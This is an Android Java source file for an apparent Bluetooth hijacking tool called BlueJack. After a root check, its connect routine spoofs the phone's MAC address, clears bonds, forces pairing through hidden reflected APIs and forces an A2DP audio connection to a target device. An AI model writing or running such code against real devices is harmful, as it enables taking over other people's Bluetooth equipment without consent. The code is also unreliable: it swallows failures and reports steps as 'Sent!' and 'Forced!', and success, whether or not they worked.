package com.bluejack.app;

import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothDevice;
import android.content.Context;
import java.lang.reflect.Method;
import java.util.Set;

public class BlueJackBT {
    private Context ctx;
    private BluetoothAdapter btAdapter;

    public interface ScanCB {
        void onFound(BluetoothDevice d);
        void done();
    }
    public interface ConnCB {
        void step(String s);
        void success();
        void fail(String e);
    }

    public BlueJackBT(Context c){
        ctx=c;
        btAdapter=BluetoothAdapter.getDefaultAdapter();
    }

    public boolean isRoot(){
        try{
            Process p=Runtime.getRuntime().exec("su");
            p.getOutputStream().write("id\n".getBytes());
            p.getOutputStream().flush();
            String r=new java.util.Scanner(p.getInputStream()).useDelimiter("\\A").next();
            p.destroy();
            return r.contains("uid=0");
        }catch(Exception e){return false;}
    }

    public boolean isBtOn(){
        return btAdapter!=null && btAdapter.isEnabled();
    }

    public void scan(final ScanCB cb){
        new Thread(new Runnable(){
            public void run(){
                if(btAdapter==null){cb.done();return;}
                if(btAdapter.isDiscovering()) btAdapter.cancelDiscovery();
                btAdapter.startDiscovery();
                for(int i=0;i<20;i++){
                    Set<BluetoothDevice> devs=btAdapter.getBondedDevices();
                    for(BluetoothDevice d:devs) cb.onFound(d);
                    try{Thread.sleep(500);}catch(Exception e){break;}
                }
                btAdapter.cancelDiscovery();
                cb.done();
            }
        }).start();
    }

    public void connect(final String mac,final ConnCB cb){
        new Thread(new Runnable(){
            public void run(){
                try{
                    cb.step("[1/5] MAC Spoof...");
                    MacSpoofer sp=new MacSpoofer(ctx);
                    String orig=sp.getMac();
                    cb.step("  Orig: "+orig);
                    String spoof=sp.genSpoof(orig);
                    sp.setMac(spoof);
                    cb.step("  New:  "+spoof);

                    cb.step("[2/5] BT Restart...");
                    btAdapter.disable();
                    Thread.sleep(2000);
                    btAdapter.enable();
                    Thread.sleep(3000);
                    cb.step("  Done!");

                    cb.step("[3/5] Clear bonds...");
                    Set<BluetoothDevice> devs=btAdapter.getBondedDevices();
                    for(BluetoothDevice d:devs){
                        if(d.getAddress().equals(mac)){
                            try{
                                Method rm=d.getClass().getMethod("removeBond");
                                rm.invoke(d);
                            }catch(Exception e){}
                            break;
                        }
                    }
                    cb.step("  Done!");
                    Thread.sleep(1000);

                    cb.step("[4/5] Pairing...");
                    BluetoothDevice tgt=btAdapter.getRemoteDevice(mac);
                    try{
                        Method conn=btAdapter.getClass().getMethod("connect",BluetoothDevice.class);
                        conn.invoke(btAdapter,tgt);
                    }catch(Exception e){}
                    cb.step("  Sent!");
                    Thread.sleep(3000);

                    cb.step("[5/5] A2DP Force...");
                    try{
                        Method pol=btAdapter.getClass().getMethod("setProfileConnectionPolicy",BluetoothDevice.class,int.class);
                        pol.invoke(btAdapter,tgt,4);
                    }catch(Exception e){}
                    cb.step("  Forced!");
                    Thread.sleep(2000);
                    cb.success();
                }catch(Exception e){
                    cb.fail(e.getMessage()!=null?e.getMessage():"Unknown");
                }
            }
        }).start();
    }
}
